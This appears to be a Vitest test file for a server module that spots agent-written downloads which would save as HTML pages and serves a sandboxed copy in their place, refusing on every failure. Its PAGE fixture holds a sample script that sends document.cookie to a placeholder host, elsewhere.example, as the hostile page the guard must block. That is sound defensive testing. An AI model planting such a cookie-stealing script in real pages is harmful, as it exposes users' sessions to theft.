// @vitest-environment node
/**
 * Which downloads are web pages, and the copy a person takes away instead (TASK-1300).
 *
 * `savesAsPage` is the boundary. A name it misses goes out as the agent wrote it, and opens from disk as a page with
 * nothing between it and the network. So the names below are judged as a computer would SAVE them, not as the agent
 * typed them: the header cuts a name to 255 characters and turns anything outside `[A-Za-z0-9._ -]` into `_`, and
 * Windows drops trailing dots and spaces.
 *
 * `makePageCopy` asks `attachments:download-copy` (a fake on a bare bus here; @ax/attachments tests the real one) and
 * must answer every failure with a refusal, never with the page.
 */
import { describe, expect, it } from 'vitest';
import { z } from 'zod';
import {
  HookBus,
  makeAgentContext,
  PluginError,
  sanitizeContentDispositionFilename,
  type AgentContext,
} from '@ax/core';
import { ATTACHMENT_FILENAME_MAX } from '@ax/ipc-protocol';
import {
  HTML_COPY_MAX_PAGE_BYTES,
  makePageCopy,
  PAGE_EXTENSIONS,
  pageSizeRefusal,
  savesAsPage,
  sourceDownloadName,
} from '../../server/page-download-copy.js';

const HOOK = 'attachments:download-copy';
const PAGE = Buffer.from('<p id="t">hi</p><script>fetch("https://elsewhere.example/?" + document.cookie)</script>');
const COPY_TEXT = '<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src \'none\'">copy';

interface Logged {
  event: string;
  fields: Record<string, unknown> | undefined;
}

/** A ctx whose logger records every line: warnings in `warns`, every other level in `others`. */
function loggedCtx(): { ctx: AgentContext; warns: Logged[]; others: Logged[] } {
  const warns: Logged[] = [];
  const others: Logged[] = [];
  const record =
    (into: Logged[]) =>
    (event: string, fields?: Record<string, unknown>): void => {
      into.push({ event, fields });
    };
  const logger = {
    debug: record(others),
    info: record(others),
    warn: record(warns),
    error: record(others),
    child: () => logger,
  };
  return { ctx: makeAgentContext({ sessionId: 's1', agentId: 'a1', userId: 'u1', logger }), warns, others };
}

/** A bus with no stall watch, so the only log lines are the ones under test. */
const bareBus = (): HookBus => new HookBus({ stallWarnMs: Infinity });

describe('savesAsPage', () => {
  it.each([
    'report.html', 'REPORT.HTML', 'a.htm', 'a.shtml', 'a.shtm', 'a.ehtml',
    'a.html.', 'a.html ', 'a.html. . ', '.html', 'a b.html',
  ])('%j saves as a web page', (n) => expect(savesAsPage(n)).toBe(true));

  it('judges the name the header carries: cut to 255 characters, a longer name can end in a page extension', () => {
    expect(savesAsPage('a'.repeat(251) + '.htmlx')).toBe(true); // saved as …a.htm
    expect(savesAsPage('a'.repeat(250) + '.shtmlz')).toBe(true); // saved as …a.shtm
    // Cut first, then the trailing dot goes: saved as …a.html (the other order would be left with `.html.`).
    expect(savesAsPage('a'.repeat(249) + '.html.xyz')).toBe(true);
    // The cut can take a page extension away too: saved as …a.h, which nothing opens as a page.
    expect(savesAsPage('a'.repeat(253) + '.html')).toBe(false);
  });

  it.each([
    'a.html.txt', 'a.htmlx', 'a.md', 'a', 'html', 'a.xhtml', 'a.svg', 'a.xml', 'a.mhtml',
    // A zero-width space after the extension: the header carries it as `_`, so it is saved as `a.html_`.
    'a.html​',
    'a.ht ml',
  ])('%j does not', (n) => expect(savesAsPage(n)).toBe(false));

  it('is exactly the five page extensions (TASK-1298 owns the XML family)', () =>
    expect([...PAGE_EXTENSIONS].sort()).toEqual(['ehtml', 'htm', 'html', 'shtm', 'shtml']));
});

it('sourceDownloadName names the stored bytes a .txt the header carries whole', () => {
  expect(sourceDownloadName('Brooklyn.html')).toBe('Brooklyn.html.txt');
  expect(sourceDownloadName('a'.repeat(300) + '.html')).toBe('a'.repeat(251) + '.txt');
  expect(sourceDownloadName('...')).toBe('download.txt');
  expect(sourceDownloadName('x"\r\n.html')).toBe('x___.html.txt');
  // Whatever the name: the header carries it unchanged, `.txt` and all, so it never saves as a page.
  for (const n of ['Brooklyn.html', 'a'.repeat(300) + '.html', 'a'.repeat(251) + '.htmlx', 'a.html. . ', '']) {
    const source = sourceDownloadName(n);
    expect(sanitizeContentDispositionFilename(source)).toBe(source);
    expect(savesAsPage(source)).toBe(false);
  }
});

it('pageSizeRefusal answers 413 file-too-large only above HTML_COPY_MAX_PAGE_BYTES, logged html_too_large by its code alone', () => {
  const { ctx, warns, others } = loggedCtx();
  expect(pageSizeRefusal(ctx, 0)).toBeUndefined();
  expect(pageSizeRefusal(ctx, HTML_COPY_MAX_PAGE_BYTES)).toBeUndefined();
  expect(warns).toEqual([]);
  expect(pageSizeRefusal(ctx, HTML_COPY_MAX_PAGE_BYTES + 1)).toStrictEqual({ status: 413, error: 'file-too-large' });
  // A size that is not a number is refused, not waved through.
  expect(pageSizeRefusal(ctx, Number.NaN)).toStrictEqual({ status: 413, error: 'file-too-large' });
  expect(warns).toEqual([
    { event: 'page_download_refused', fields: { code: 'html_too_large' } },
    { event: 'page_download_refused', fields: { code: 'html_too_large' } },
  ]);
  expect(others).toEqual([]);
});

describe('makePageCopy', () => {
  /** A bus whose copy hook records what it is asked, and answers with `answer()`. */
  function copyingBus(answer: () => unknown = () => ({ bytes: Buffer.from(COPY_TEXT) })) {
    const bus = bareBus();
    const asked: Array<{ ctx: AgentContext; input: unknown }> = [];
    bus.registerService<unknown, unknown>(HOOK, 'fake-attachments', async (ctx, input) => {
      asked.push({ ctx, input });
      return answer();
    });
    return { bus, asked };
  }

  it('asks attachments:download-copy on the caller’s ctx with the bytes and the name as given, and returns its bytes', async () => {
    // The answer is a view into the middle of a bigger buffer: the result must be exactly that view's bytes.
    const pool = Buffer.from(`head${COPY_TEXT}tail`);
    const answer = new Uint8Array(pool.buffer, pool.byteOffset + 4, COPY_TEXT.length);
    const { bus, asked } = copyingBus(() => ({ bytes: answer }));
    const { ctx, warns, others } = loggedCtx();

    const out = await makePageCopy(bus, ctx, { bytes: PAGE, filename: 'Q3 report.html' });

    expect(asked).toHaveLength(1);
    expect(asked[0]!.ctx).toBe(ctx);
    expect(asked[0]!.input).toStrictEqual({ bytes: PAGE, filename: 'Q3 report.html' });
    if (!out.ok) throw new Error(`expected the copy, got ${JSON.stringify(out)}`);
    expect(Buffer.isBuffer(out.bytes)).toBe(true);
    expect(out.bytes.toString('utf8')).toBe(COPY_TEXT);
    // A view of the answer, not a second copy of up to megabytes.
    expect(out.bytes.buffer).toBe(answer.buffer);
    expect(out.bytes.byteOffset).toBe(answer.byteOffset);
    expect(warns).toEqual([]);
    expect(others).toEqual([]);
  });

  it('cuts a name longer than the hook takes to its first ATTACHMENT_FILENAME_MAX characters', async () => {
    const { bus, asked } = copyingBus();
    const name = 'n'.repeat(ATTACHMENT_FILENAME_MAX + 500) + '.html';
    const out = await makePageCopy(bus, loggedCtx().ctx, { bytes: PAGE, filename: name });
    expect(out.ok).toBe(true);
    expect((asked[0]!.input as { filename: string }).filename).toBe(name.slice(0, ATTACHMENT_FILENAME_MAX));
  });

  it('refuses a page over HTML_COPY_MAX_PAGE_BYTES as 413 file-too-large without asking the hook, logged html_too_large; exactly the cap is asked', async () => {
    const { bus, asked } = copyingBus();
    const over = loggedCtx();
    expect(
      await makePageCopy(bus, over.ctx, { bytes: new Uint8Array(HTML_COPY_MAX_PAGE_BYTES + 1), filename: 'big.html' }),
    ).toStrictEqual({ ok: false, status: 413, error: 'file-too-large' });
    expect(asked).toHaveLength(0);
    expect(over.warns).toEqual([{ event: 'page_download_refused', fields: { code: 'html_too_large' } }]);

    const atCap = loggedCtx();
    const atCapPage = { bytes: new Uint8Array(HTML_COPY_MAX_PAGE_BYTES), filename: 'big.html' };
    const out = await makePageCopy(bus, atCap.ctx, atCapPage);
    expect(out.ok).toBe(true);
    expect(asked).toHaveLength(1);
    expect(atCap.warns).toEqual([]);
  });

  it.each([
    ['refused', { status: 422, error: 'page-refused' }],
    ['unavailable', { status: 503, error: 'page-copy-unavailable' }],
  ] as const)('maps %s to %j, logging nothing of its own (the hook logged it)', async (code, refusal) => {
    const bus = bareBus();
    bus.registerService(HOOK, '@ax/attachments', async () => {
      throw new PluginError({ code, plugin: '@ax/attachments', hookName: HOOK, message: 'a page refusal' });
    });
    const { ctx, warns, others } = loggedCtx();
    expect(await makePageCopy(bus, ctx, { bytes: PAGE, filename: 'a.html' })).toStrictEqual({ ok: false, ...refusal });
    expect(warns).toEqual([]);
    expect(others).toEqual([]);
  });

  /** Each way the hook can fail that nobody planned for, and the code it is logged by. */
  const UNPLANNED: Array<[label: string, register: (bus: HookBus) => void, code: string]> = [
    [
      'timeout',
      (bus) =>
        bus.registerService<unknown, unknown>(
          HOOK,
          'fake-attachments',
          // Too late, and with the page itself: neither reaches the result.
          () => new Promise((resolve) => setTimeout(() => resolve({ bytes: PAGE }), 50)),
          { timeoutMs: 5 },
        ),
      'timeout',
    ],
    [
      'invalid-return',
      (bus) =>
        bus.registerService<unknown, unknown>(HOOK, 'fake-attachments', async () => ({ bytes: 'not bytes' }), {
          returns: z.object({ bytes: z.instanceof(Uint8Array) }),
        }),
      'invalid-return',
    ],
    [
      'an answer with no bytes in it, from a hook that declares no shape',
      (bus) => bus.registerService<unknown, unknown>(HOOK, 'fake-attachments', async () => ({ page: PAGE })),
      'invalid-return',
    ],
    [
      // A real guard copy is never byte-identical to its page, so an answer that is one is the stored page handed
      // back, not a copy. Never passed through.
      'an answer that echoes the page it was given, byte for byte',
      (bus) =>
        bus.registerService<{ bytes: Uint8Array }, unknown>(HOOK, 'fake-attachments', async (_ctx, input) => ({
          bytes: new Uint8Array(input.bytes),
        })),
      'invalid-return',
    ],
    [
      'a plain Error',
      (bus) =>
        bus.registerService(HOOK, 'fake-attachments', async () => {
          throw new Error('could not copy /agents/a1/Q3 report.html');
        }),
      'unknown',
    ],
    [
      'a code that is not a code',
      (bus) =>
        bus.registerService(HOOK, 'fake-attachments', async () => {
          throw new PluginError({ code: 'Q3 report.html broke', plugin: 'fake-attachments', message: 'no' });
        }),
      'unknown',
    ],
    ['no hook registered', () => undefined, 'no-service'],
  ];

  it.each(UNPLANNED)(
    '%s is 503 page-copy-unavailable, logged page_download_copy_failed by code; the result never holds the page',
    async (_label, register, code) => {
      const bus = bareBus();
      register(bus);
      const { ctx, warns, others } = loggedCtx();
      const out = await makePageCopy(bus, ctx, { bytes: PAGE, filename: 'Q3 report.html' });
      expect(out).toStrictEqual({ ok: false, status: 503, error: 'page-copy-unavailable' });
      expect(warns).toEqual([{ event: 'page_download_copy_failed', fields: { code } }]);
      expect(others).toEqual([]);
      // Codes only: never the name, a path, or a byte of the page.
      expect(JSON.stringify(warns)).not.toMatch(/Q3|report|agents|<p/);
    },
  );
});
